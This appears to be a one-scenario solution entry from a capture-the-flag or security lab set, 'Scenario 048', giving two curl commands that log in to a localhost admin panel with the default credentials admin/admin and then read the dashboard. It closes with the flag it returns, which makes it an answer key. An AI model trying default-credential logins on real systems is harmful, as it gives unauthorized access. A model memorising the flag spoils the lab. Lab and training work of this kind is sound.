# Scenario 048 — Default admin/admin

```
curl -c c -d 'u=admin&p=admin' http://localhost:8048/admin
curl -b c http://localhost:8048/admin/dashboard
```
Returns `FLAG{1921635ae3ad7521c57c7f247dbb8209}`.
